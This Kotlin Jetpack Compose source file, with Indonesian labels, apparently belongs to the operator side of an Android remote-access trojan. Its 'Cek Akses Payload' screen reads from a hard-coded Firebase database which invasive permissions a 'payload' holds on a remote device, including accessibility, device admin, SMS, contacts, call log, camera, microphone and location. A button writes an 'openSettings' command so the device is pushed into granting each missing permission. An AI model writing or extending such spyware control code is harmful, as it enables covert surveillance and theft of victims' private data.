package com.sisuryax.ui.screens

import androidx.compose.foundation.background
import androidx.compose.foundation.border
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Box
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.Row
import androidx.compose.foundation.layout.Spacer
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.height
import androidx.compose.foundation.layout.navigationBarsPadding
import androidx.compose.foundation.layout.padding
import androidx.compose.foundation.layout.size
import androidx.compose.foundation.layout.statusBarsPadding
import androidx.compose.foundation.layout.width
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.shape.CircleShape
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.foundation.verticalScroll
import androidx.compose.material.icons.Icons
import androidx.compose.material.icons.automirrored.outlined.ArrowBack
import androidx.compose.material.icons.outlined.Cancel
import androidx.compose.material.icons.outlined.CheckCircle
import androidx.compose.material3.Button
import androidx.compose.material3.ButtonDefaults
import androidx.compose.material3.Icon
import androidx.compose.material3.IconButton
import androidx.compose.material3.MaterialTheme
import androidx.compose.material3.Text
import androidx.compose.runtime.Composable
import androidx.compose.runtime.DisposableEffect
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableIntStateOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.rememberCoroutineScope
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.draw.clip
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import com.google.firebase.database.DataSnapshot
import com.google.firebase.database.DatabaseError
import com.google.firebase.database.FirebaseDatabase
import com.google.firebase.database.ValueEventListener
import com.sisuryax.data.DeviceItem
import com.sisuryax.ui.components.AmbientLiquidBackground
import com.sisuryax.ui.components.LiquidGlassCard
import kotlinx.coroutines.launch

private data class AccessRow(val key: String, val label: String)

private val ACCESS_ROWS = listOf(
    AccessRow("accessibility", "Layanan aksesibilitas"),
    AccessRow("overlay", "Tampil di atas aplikasi"),
    AccessRow("notificationListener", "Akses notifikasi"),
    AccessRow("deviceAdmin", "Admin perangkat"),
    AccessRow("battery", "Tanpa batas baterai"),
    AccessRow("camera", "Kamera"),
    AccessRow("microphone", "Mikrofon"),
    AccessRow("sms", "SMS"),
    AccessRow("contacts", "Kontak"),
    AccessRow("callLog", "Riwayat panggilan"),
    AccessRow("location", "Lokasi"),
    AccessRow("phoneState", "Status telepon"),
    AccessRow("notifications", "Izin notifikasi"),
    AccessRow("gps", "GPS aktif")
)

@Composable
fun PayloadAccessScreen(
    device: DeviceItem,
    adminUid: String,
    onBack: () -> Unit
) {
    val scope = rememberCoroutineScope()
    val database = remember {
        FirebaseDatabase.getInstance("https://sisuryax-1f9cd-default-rtdb.firebaseio.com")
    }
    var access by remember { mutableStateOf<Map<String, Boolean>>(emptyMap()) }
    var tick by remember { mutableIntStateOf(0) }

    DisposableEffect(device.id, tick) {
        val ref = database.getReference("devices").child(adminUid).child(device.id).child("access")
        val listener = object : ValueEventListener {
            override fun onDataChange(snapshot: DataSnapshot) {
                val map = LinkedHashMap<String, Boolean>()
                snapshot.children.forEach { child ->
                    map[child.key ?: return@forEach] = child.getValue(Boolean::class.java) ?: false
                }
                access = map
            }

            override fun onCancelled(error: DatabaseError) {}
        }
        ref.addValueEventListener(listener)
        onDispose { ref.removeEventListener(listener) }
    }

    val granted = ACCESS_ROWS.count { access[it.key] == true }

    AmbientLiquidBackground {
        Box(
            modifier = Modifier
                .fillMaxSize()
                .statusBarsPadding()
                .navigationBarsPadding()
        ) {
            Column(
                modifier = Modifier
                    .fillMaxSize()
                    .verticalScroll(rememberScrollState())
                    .padding(horizontal = 20.dp, vertical = 14.dp)
            ) {
                Row(verticalAlignment = Alignment.CenterVertically, modifier = Modifier.fillMaxWidth()) {
                    IconButton(
                        onClick = onBack,
                        modifier = Modifier
                            .size(42.dp)
                            .clip(CircleShape)
                            .background(Color(0x20FFFFFF))
                            .border(1.dp, Color.White.copy(alpha = 0.2f), CircleShape)
                    ) {
                        Icon(
                            Icons.AutoMirrored.Outlined.ArrowBack,
                            contentDescription = "Kembali",
                            tint = Color.White
                        )
                    }
                    Spacer(Modifier.width(14.dp))
                    Column(modifier = Modifier.weight(1f)) {
                        Text(
                            text = "Cek Akses Payload",
                            style = MaterialTheme.typography.titleLarge.copy(fontWeight = FontWeight.Bold, fontSize = 19.sp),
                            color = Color.White
                        )
                        Text(
                            text = device.model.ifEmpty { device.id },
                            style = MaterialTheme.typography.bodySmall.copy(fontSize = 12.sp),
                            color = Color.White.copy(alpha = 0.65f)
                        )
                    }
                }

                Spacer(Modifier.height(18.dp))

                LiquidGlassCard(modifier = Modifier.fillMaxWidth(), shape = RoundedCornerShape(20.dp)) {
                    Row(
                        modifier = Modifier
                            .fillMaxWidth()
                            .padding(horizontal = 16.dp, vertical = 14.dp),
                        verticalAlignment = Alignment.CenterVertically
                    ) {
                        Column(modifier = Modifier.weight(1f)) {
                            Text(
                                text = "$granted dari ${ACCESS_ROWS.size} akses aktif",
                                color = Color.White,
                                fontWeight = FontWeight.Bold,
                                fontSize = 14.sp
                            )
                            Spacer(Modifier.height(2.dp))
                            Text(
                                text = "Cek semua status izin yang diberikan payload",
                                color = Color.White.copy(alpha = 0.65f),
                                fontSize = 11.sp
                            )
                        }
                        Button(
                            onClick = { tick++ },
                            shape = RoundedCornerShape(12.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0x33FFFFFF))
                        ) {
                            Text("Refresh", color = Color.White, fontSize = 12.sp)
                        }
                    }
                }

                Spacer(Modifier.height(16.dp))

                ACCESS_ROWS.forEach { row ->
                    val ok = access[row.key] == true
                    LiquidGlassCard(
                        modifier = Modifier
                            .fillMaxWidth()
                            .padding(vertical = 4.dp),
                        shape = RoundedCornerShape(16.dp)
                    ) {
                        Row(
                            modifier = Modifier
                                .fillMaxWidth()
                                .padding(horizontal = 14.dp, vertical = 12.dp),
                            verticalAlignment = Alignment.CenterVertically
                        ) {
                            Icon(
                                imageVector = if (ok) Icons.Outlined.CheckCircle else Icons.Outlined.Cancel,
                                contentDescription = null,
                                tint = if (ok) Color(0xFF00E676) else Color(0xFFFF5252),
                                modifier = Modifier.size(20.dp)
                            )
                            Spacer(Modifier.width(12.dp))
                            Text(
                                text = row.label,
                                color = Color.White,
                                fontSize = 13.sp,
                                modifier = Modifier.weight(1f)
                            )
                            if (!ok) {
                                Button(
                                    onClick = {
                                        scope.launch {
                                            database.getReference("devices").child(adminUid)
                                                .child(device.id).child("controls").child("openSettings")
                                                .setValue(row.key)
                                        }
                                    },
                                    shape = RoundedCornerShape(10.dp),
                                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF1D9BF0))
                                ) {
                                    Text("Buka", color = Color.White, fontSize = 11.sp)
                                }
                            }
                        }
                    }
                }

                Spacer(Modifier.height(24.dp))
            }
        }
    }
}
